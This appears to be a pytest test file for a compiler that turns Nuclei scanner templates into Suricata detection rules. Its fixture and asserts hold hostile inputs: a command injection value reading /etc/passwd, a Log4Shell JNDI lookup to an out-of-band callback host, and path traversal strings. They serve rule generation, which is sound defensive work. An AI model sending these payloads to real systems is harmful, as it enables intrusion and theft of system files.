"""nuclei2suricata compiler (D2): literals only, escaped, capped, generic requests rejected."""
from __future__ import annotations

import pathlib
import sys

import yaml

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
import compile as C  # noqa: E402

RAW = yaml.safe_load('''
id: CVE-2099-0001
http:
  - raw:
      - |
        POST /cgi-bin/vuln.cgi?cmd={{randstr}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        X-Exploit: ${jndi:ldap://{{interactsh-url}}/a}

        action=run&payload=;cat /etc/passwd;&tok={{rand_int(1,9)}}
    matchers:
      - type: word
        words: ["root:x:0:0"]
''')


def test_literals_split_on_template_variables():
    assert C.literals("/a{{x}}b/c{{y}}") == ["/a", "b/c"]


def test_escape_reserved_bytes_as_hex():
    assert C.escape('a;b"c\\d|e') == "a|3B|b|22|c|5C|d|7C|e"
    assert C.escape("x\r\ny") == "x|0D 0A|y"


def test_raw_request_compiles_to_literal_contents_only():
    r = C.compile_template(RAW, "CVE-2099-0001", "http/cves/2099/CVE-2099-0001.yaml", 9100000)
    assert r["status"] == "compiled" and len(r["rules"]) == 1
    rule = r["rules"][0]["rule"]
    assert 'http.method; content:"POST"' in rule
    assert 'http.uri; content:"/cgi-bin/vuln.cgi?"' in rule          # normalised buffer, path and
    assert 'http.uri; content:"cmd="' in rule                        # each parameter apart (FR-DET-03)
    assert 'http.request_body; content:"action=run&payload=|3B|cat /etc/passwd|3B|&tok="' in rule
    assert "randstr" not in rule and "interactsh" not in rule, "variable parts are never matched"
    assert "root:x:0:0" not in rule, "matchers are response-side and not compiled"
    assert "reference:cve,2099-0001" in rule and "sid:9100000" in rule


def test_generic_requests_are_rejected_with_a_reason():
    doc = {"id": "x", "http": [{"method": "GET", "path": ["{{BaseURL}}/", "{{BaseURL}}/login"]}]}
    r = C.compile_template(doc, "CVE-2099-0002", "p", 9100100)
    assert r["status"] == "rejected" and "nothing distinctive" in r["reason"]


def test_non_http_templates_are_unsupported():
    r = C.compile_template({"id": "x", "javascript": [{"code": "1"}]}, "CVE-2099-0003", "p", 1)
    assert r["status"] == "unsupported" and r["reason"] == "protocol javascript"


def test_long_literals_are_capped():
    doc = {"id": "x", "http": [{"method": "POST", "path": ["{{BaseURL}}/upload.do"], "body": "A" * 5000}]}
    rule = C.compile_template(doc, "CVE-2099-0004", "p", 1)["rules"][0]
    assert all(len(c["literal"]) <= C.MAX_LITERAL for c in rule["contents"])


def test_uri_literals_go_to_the_normalised_buffer_decoded_except_traversal():
    assert C.uri_buffer("/a/b.php?x=1") == ("http.uri", "/a/b.php?x=1")
    assert C.uri_buffer("/index.action?%23a%3d1") == ("http.uri", "/index.action?#a=1")
    # traversal: normalisation would erase what is being detected, so the raw buffer stays
    assert C.uri_buffer("/..%2F..%2Fetc/passwd") == ("http.uri.raw", "/..%2F..%2Fetc/passwd")
    assert C.uri_buffer("/a/../b")[0] == "http.uri.raw" and C.uri_buffer("/a//b")[0] == "http.uri.raw"
    assert C.uri_buffer("/x%C3%A9")[0] == "http.uri.raw"                      # non-ASCII once decoded


def test_a_query_is_split_into_order_free_parameters():
    assert C.uri_fragments("/admin/a.php?x=1&yy=22") == [("http.uri", "/admin/a.php?"), ("http.uri", "x=1"),
                                                     ("http.uri", "yy=22")]
    assert C.uri_fragments("/?a=1&b=2") == [("http.uri", "/?a=1&b=2")]    # nothing distinctive alone: whole
    assert C.uri_fragments("/..%2Fetc?x=1") == [("http.uri.raw", "/..%2Fetc?x=1")]   # traversal stays whole
